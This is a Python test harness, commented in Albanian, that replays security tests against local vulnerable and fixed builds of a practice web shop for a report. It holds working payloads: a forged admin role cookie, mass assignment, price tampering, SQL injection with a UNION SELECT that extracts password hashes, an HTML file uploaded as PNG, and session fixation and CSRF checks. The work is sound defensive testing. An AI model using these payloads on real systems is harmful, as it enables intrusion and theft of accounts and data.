"""
Riprodhon me skript (si Repeater) te gjitha testet e raportit, kundrejt dy menyrave:
  cenueshme  -> http://127.0.0.1:5000
  rregulluar -> http://127.0.0.1:5001
Ruajn kerkesat dhe pergjigjet raw ne tests/output/ per shtojcen e raportit.
Perdorim:  python tests/run_tests.py   (pasi te jene startuar te dy instancat me --reset)
"""

import base64
import json
import os
import re
import socket
import sys
import time

OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "output")
os.makedirs(OUT, exist_ok=True)
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"


def raw(port, method, path, headers=None, body=b""):
    if isinstance(body, str):
        body = body.encode()
    h = {
        "Host": f"127.0.0.1:{port}",
        "User-Agent": UA,
        "Accept": "*/*",
        "Connection": "close",
    }
    h.update(headers or {})
    if body:
        h["Content-Length"] = str(len(body))
    req = (
        f"{method} {path} HTTP/1.1\r\n"
        + "".join(f"{k}: {v}\r\n" for k, v in h.items())
        + "\r\n"
    )
    req = req.encode() + body
    t0 = time.perf_counter()
    s = socket.create_connection(("127.0.0.1", port))
    s.sendall(req)
    data = b""
    while True:
        c = s.recv(65536)
        if not c:
            break
        data += c
    s.close()
    ms = (time.perf_counter() - t0) * 1000
    head, _, rbody = data.partition(b"\r\n\r\n")
    status = int(head.split(b" ")[1])
    hdrs = {}
    cookies = {}
    for line in head.decode("latin1").split("\r\n")[1:]:
        k, _, v = line.partition(": ")
        hdrs.setdefault(k.lower(), []).append(v)
        if k.lower() == "set-cookie":
            ck, _, cv = v.split(";")[0].partition("=")
            cookies[ck] = cv
    return {
        "req": req.decode("utf-8", "replace"),
        "resp_head": head.decode("latin1"),
        "body": rbody.decode("utf-8", "replace"),
        "status": status,
        "headers": hdrs,
        "cookies": cookies,
        "ms": ms,
    }


def form(d):
    from urllib.parse import urlencode

    return urlencode(d)


class Client:
    def __init__(self, port):
        self.port = port
        self.jar = {}

    def cookie_hdr(self):
        return "; ".join(f"{k}={v}" for k, v in self.jar.items() if v)

    def send(self, method, path, headers=None, body=b"", ct=None, use_cookies=True):
        h = dict(headers or {})
        if use_cookies and self.jar:
            h["Cookie"] = self.cookie_hdr()
        if ct:
            h["Content-Type"] = ct
        r = raw(self.port, method, path, h, body)
        for k, v in r["cookies"].items():
            self.jar[k] = v
        return r

    def csrf(self, path="/login"):
        r = self.send("GET", path)
        m = re.search(r'name="csrf" value="([0-9a-f]*)"', r["body"])
        return m.group(1) if m else ""

    def login(self, u, p):
        tok = self.csrf()
        return self.send(
            "POST",
            "/login",
            body=form({"csrf": tok, "username": u, "password": p}),
            ct="application/x-www-form-urlencoded",
        )

    def post_form(self, path, data, page="/profile"):
        d = dict(data)
        if "csrf" not in d:
            d["csrf"] = self.csrf(page)
        return self.send(
            "POST", path, body=form(d), ct="application/x-www-form-urlencoded"
        )


RESULTS = {}


def save(tid, mode, label, r):
    RESULTS.setdefault(tid, {}).setdefault(mode, []).append(
        {
            "label": label,
            "req": r["req"],
            "resp_head": r["resp_head"],
            "body": r["body"][:6000],
            "status": r["status"],
            "ms": round(r["ms"], 1),
        }
    )


def text_between(body, a, b):
    i = body.find(a)
    if i < 0:
        return ""
    j = body.find(b, i + len(a))
    return body[i:j]


def run(mode, port):
    print(f"\n===== {mode} :{port} =====")
    arta = Client(port)
    arta.login("arta", "Arta!2026")
    besa = Client(port)
    besa.login("besa", "Besa!2026")

    # T1 IDOR
    r = arta.send("GET", "/orders/1001")
    save("T1", mode, "Arta -> /orders/1001", r)
    rb = besa.send("GET", "/orders/1001")
    save("T1", mode, "Besa -> /orders/1001", rb)
    print("T1 IDOR arta->1001:", r["status"], "Besa" in r["body"])

    # T2 Decoder: roli ne cookie ui
    ui = arta.jar.get("ui", "")
    dec = json.loads(base64.b64decode(ui))
    r0 = arta.send("GET", "/admin")
    save("T2", mode, "Arta /admin me ui origjinal", r0)
    dec["role"] = "admin"
    forged = base64.b64encode(json.dumps(dec).encode()).decode()
    saved_ui = arta.jar["ui"]
    arta.jar["ui"] = forged
    r = arta.send("GET", "/admin")
    save("T2", mode, "Arta /admin me ui te modifikuar (role=admin)", r)
    arta.jar["ui"] = saved_ui
    print(
        "T2 cookie role:",
        r0["status"],
        "->",
        r["status"],
        "ui decoded:",
        base64.b64decode(ui).decode(),
        "forged:",
        forged,
    )

    # T3 veprim administrativ nga perdorues i zakonshem
    tok = arta.csrf("/profile")
    r = arta.send(
        "POST",
        "/admin/product/update",
        body=form({"csrf": tok, "product_id": 2, "price": "0.01", "stock": 80}),
        ct="application/x-www-form-urlencoded",
        headers={"Accept": "application/json"},
    )
    save("T3", mode, "Arta POST /admin/product/update price=0.01", r)
    pr = arta.send("GET", "/product?id=2")
    save("T3", mode, "Verifikimi /product?id=2", pr)
    print(
        "T3 admin action:",
        r["status"],
        r["body"][:60].strip(),
        "| price now:",
        re.search(r"Çmimi: ([0-9.]+)", pr["body"]).group(1),
    )

    # T4 mass assignment
    r0 = arta.send("GET", "/api/me")
    save("T4", mode, "GET /api/me (para)", r0)
    body = json.dumps(
        {"full_name": "Arta Testuese", "role": "admin", "store_credit": 500}
    )
    r = arta.send(
        "POST",
        "/api/profile",
        body=body,
        ct="application/json",
        headers={"Origin": f"http://127.0.0.1:{port}"},
    )
    save("T4", mode, "POST /api/profile me role/store_credit", r)
    r2 = arta.send("GET", "/api/me")
    save("T4", mode, "GET /api/me (pas)", r2)
    print(
        "T4 mass assign:", r["status"], r["body"].strip(), "| me:", r2["body"].strip()
    )
    # kthe rolin ne customer per testet e tjera (vetem ne menyren e cenueshme ka ndryshuar)
    if json.loads(r2["body"])["role"] == "admin":
        arta.send(
            "POST",
            "/api/profile",
            body=json.dumps({"role": "customer", "store_credit": 0}),
            ct="application/json",
        )

    # T5 cmimi i manipuluar
    tok = arta.csrf("/product?id=1")
    r = arta.send(
        "POST",
        "/cart/add",
        body=form({"csrf": tok, "product_id": 1, "price": "1.00", "qty": 1}),
        ct="application/x-www-form-urlencoded",
    )
    save("T5", mode, "POST /cart/add price=749.0 -> 1.00", r)
    c = arta.send("GET", "/cart")
    save("T5", mode, "GET /cart", c)
    print(
        "T5 price:",
        r["status"],
        "cart total:",
        re.search(r'id="total">([^<]+)', c["body"]).group(1),
    )

    # T6 sasi negative
    tok = arta.csrf("/product?id=2")
    r = arta.send(
        "POST",
        "/cart/add",
        body=form({"csrf": tok, "product_id": 5, "price": "59.9", "qty": -3}),
        ct="application/x-www-form-urlencoded",
    )
    save("T6", mode, "POST /cart/add qty=-3", r)
    c = arta.send("GET", "/cart")
    save("T6", mode, "GET /cart", c)
    print(
        "T6 negative qty:",
        r["status"],
        (
            r["resp_head"].split("Location: ")[-1].split("\r\n")[0]
            if "Location" in r["resp_head"]
            else ""
        ),
        "| total:",
        re.search(r'id="total">([^<]+)', c["body"]).group(1),
    )
    # pastro shporten
    for iid in re.findall(r'name="item_id" value="(\d+)"', c["body"]):
        arta.post_form("/cart/remove", {"item_id": iid}, page="/cart")

    # T7 kuponi dy here
    tok = arta.csrf("/product?id=3")
    arta.send(
        "POST",
        "/cart/add",
        body=form({"csrf": tok, "product_id": 3, "price": "32.0", "qty": 2}),
        ct="application/x-www-form-urlencoded",
    )
    for k in range(3):
        r = arta.post_form("/cart/coupon", {"code": "WELCOME10"}, page="/cart")
        save("T7", mode, f"POST /cart/coupon WELCOME10 (#{k+1})", r)
    c = arta.send("GET", "/cart")
    save("T7", mode, "GET /cart pas 3 aplikimeve", c)
    print(
        "T7 coupon:",
        re.search(r"Kuponët: ([^<]+)", c["body"]).group(1).strip(),
        "| discount",
        re.search(r'id="discount">([^<]+)', c["body"]).group(1),
        "| msg:",
        re.findall(r"msg=([^\r\n]+)", r["resp_head"]),
    )
    # porosia (lokale, testuese) - pastaj kuponi provohet perseri pas porosise
    tok = arta.csrf("/checkout")
    o = arta.send(
        "POST",
        "/checkout",
        body=form({"csrf": tok, "address": "Adresë testuese", "phone": "000"}),
        ct="application/x-www-form-urlencoded",
    )
    save("T7", mode, "POST /checkout", o)
    loc = re.search(r"Location: (\S+)", o["resp_head"])
    print("   checkout ->", o["status"], loc.group(1) if loc else "")

    # T8 XSS e reflektuar (marker i padëmshëm)
    r = arta.send("GET", "/search?q=test123%3Cb%3Ebold%3C%2Fb%3E")
    save("T8", mode, "GET /search?q=test123<b>bold</b>", r)
    print(
        "T8 XSS reflect:",
        "test123<b>bold</b>" in r["body"],
        "escaped:",
        "test123&lt;b&gt;" in r["body"],
    )

    # T9 SQL injection
    r0 = arta.send("GET", "/search?q=%27")
    save("T9", mode, "GET /search?q='", r0)
    r1 = arta.send("GET", "/search?q=%27%20OR%201%3D1--")
    save("T9", mode, "GET /search?q=' OR 1=1--", r1)
    r2 = arta.send(
        "GET",
        "/search?q=%27%20UNION%20SELECT%20id%2Cusername%2Crole%2Csubstr(password_hash%2C1%2C20)%20FROM%20users--",
    )
    save("T9", mode, "GET /search?q=' UNION SELECT ... FROM users--", r2)
    print(
        "T9 SQLi: quote->",
        r0["status"],
        "| OR1=1 hidden:",
        "Prototip" in r1["body"],
        "| UNION users:",
        "admin" in r2["body"] and "scrypt" in r2["body"] or "pbkdf2" in r2["body"],
    )

    # T10 upload HTML me Content-Type image/png
    tok = arta.csrf("/profile")
    bnd = "----BurpTestBoundary7MA4YWxk"
    payload = "<html><body><h1>test123 - skedar HTML i ngarkuar si avatar</h1><script>document.title='XSS-'+document.domain</script></body></html>"
    mp = (
        f'--{bnd}\r\nContent-Disposition: form-data; name="csrf"\r\n\r\n{tok}\r\n'
        f'--{bnd}\r\nContent-Disposition: form-data; name="avatar"; filename="avatar.html"\r\n'
        f"Content-Type: image/png\r\n\r\n{payload}\r\n--{bnd}--\r\n"
    )
    r = arta.send(
        "POST", "/profile/avatar", body=mp, ct=f"multipart/form-data; boundary={bnd}"
    )
    save("T10", mode, "POST /profile/avatar avatar.html (Content-Type: image/png)", r)
    g = arta.send("GET", "/uploads/avatar.html")
    save("T10", mode, "GET /uploads/avatar.html", g)
    print(
        "T10 upload:",
        r["status"],
        re.findall(r"msg=([^\r\n]+)", r["resp_head"]),
        "| GET:",
        g["status"],
        g["headers"].get("content-type"),
    )

    # T11 atributet e cookie
    fresh = Client(port)
    r = fresh.send("GET", "/login")
    save("T11", mode, "GET /login (Set-Cookie)", r)
    tok = re.search(r'name="csrf" value="([0-9a-f]*)"', r["body"]).group(1)
    sid_before = fresh.jar["SID"]
    # T12 fixation: SID para dhe pas hyrjes
    r2 = fresh.send(
        "POST",
        "/login",
        body=form({"csrf": tok, "username": "besa", "password": "Besa!2026"}),
        ct="application/x-www-form-urlencoded",
    )
    save("T11", mode, "POST /login (Set-Cookie pas hyrjes)", r2)
    save("T12", mode, "POST /login (SID para hyrjes ne Cookie)", r2)
    sid_after = fresh.jar["SID"]
    print(
        "T11 Set-Cookie:",
        r["headers"].get("set-cookie"),
        "| login:",
        r2["headers"].get("set-cookie"),
    )
    print(
        "T12 fixation: before",
        sid_before[:8],
        "after",
        sid_after[:8],
        "same:",
        sid_before == sid_after,
    )

    # T13 cookie i vjeter pas daljes
    old = fresh.jar["SID"]
    lo = fresh.send("GET", "/logout")
    save("T13", mode, "GET /logout", lo)
    replay = raw(port, "GET", "/profile", {"Cookie": f"SID={old}"})
    save("T13", mode, "GET /profile me SID te vjeter", replay)
    print(
        "T13 old cookie after logout:",
        replay["status"],
        "logged-in:",
        "Profili" in replay["body"],
    )

    # T14 header-at dhe gabimet
    r = raw(port, "GET", "/")
    save("T14", mode, "GET / (header-at)", r)
    e = raw(port, "GET", "/product?id=abc")
    save("T14", mode, "GET /product?id=abc", e)
    hs = [
        "strict-transport-security",
        "content-security-policy",
        "x-frame-options",
        "x-content-type-options",
    ]
    print(
        "T14 headers:",
        {h: (h in r["headers"]) for h in hs},
        "| Server:",
        r["headers"].get("server"),
        "| error:",
        e["status"],
        "Traceback" in e["body"],
    )

    # T15 CORS
    r = arta.send("GET", "/api/me", headers={"Origin": "https://evil.example"})
    save("T15", mode, "GET /api/me Origin: https://evil.example", r)
    print(
        "T15 CORS ACAO:",
        r["headers"].get("access-control-allow-origin"),
        r["headers"].get("access-control-allow-credentials"),
    )

    # T16 token i resetimit
    toks = []
    anon = Client(port)
    for k in range(6):
        tok = anon.csrf("/forgot")
        r = anon.send(
            "POST",
            "/forgot",
            body=form({"csrf": tok, "username": "arta"}),
            ct="application/x-www-form-urlencoded",
        )
        m = re.search(r"reset_token=(\w+)", r["body"])
        toks.append(m.group(1) if m else None)
        if k == 0:
            save("T16", mode, "POST /forgot username=arta", r)
    print("T16 tokens in response:", toks)
    with open(
        os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "mail.log"),
        encoding="utf-8",
    ) as f:
        last = f.read().strip().splitlines()[-3:]
    print("   mail.log:", [re.sub(r".*token=", "", l) for l in last])

    # N1 CSRF: POST nga origjinë e huaj pa token
    r = arta.send(
        "POST",
        "/cart/add",
        body=form({"product_id": 6, "qty": 1, "price": "9.99"}),
        ct="application/x-www-form-urlencoded",
        headers={"Origin": "https://evil.example", "Referer": "https://evil.example/"},
    )
    save("N1", mode, "POST /cart/add pa token CSRF, Origin: evil.example", r)
    print("N1 CSRF:", r["status"])

    # N2 pa kufizim te tentativave
    codes = []
    c = Client(port)
    for k in range(7):
        tok = c.csrf()
        rr = c.send(
            "POST",
            "/login",
            body=form({"csrf": tok, "username": "admin", "password": f"gabim{k}"}),
            ct="application/x-www-form-urlencoded",
        )
        codes.append(rr["status"])
        if k in (0, 6):
            save("N2", mode, f"POST /login fjalëkalim i gabuar #{k+1}", rr)
    print("N2 rate limit statuses:", codes)

    # N3 koha e pergjigjes: perdorues ekzistues vs jo-ekzistues
    times = {"besa": [], "nukekziston": []}
    for k in range(5):
        for u in times:
            c = Client(port)
            tok = c.csrf()
            rr = c.send(
                "POST",
                "/login",
                body=form({"csrf": tok, "username": u, "password": "gabim"}),
                ct="application/x-www-form-urlencoded",
            )
            times[u].append(rr["ms"])
    med = {u: sorted(v)[2] for u, v in times.items()}
    RESULTS.setdefault("N3", {})[mode] = [
        {"label": "median ms", "times": times, "median": med}
    ]
    print("N3 timing median ms:", med)


if __name__ == "__main__":
    modes = [("cenueshem", 5000), ("rregulluar", 5001)]
    if len(sys.argv) > 1:
        modes = [m for m in modes if m[0] == sys.argv[1]]
    for m, p in modes:
        run(m, p)
    with open(os.path.join(OUT, "results.json"), "w", encoding="utf-8") as f:
        json.dump(RESULTS, f, ensure_ascii=False, indent=1)
    print("\nRuajtur:", os.path.join(OUT, "results.json"))
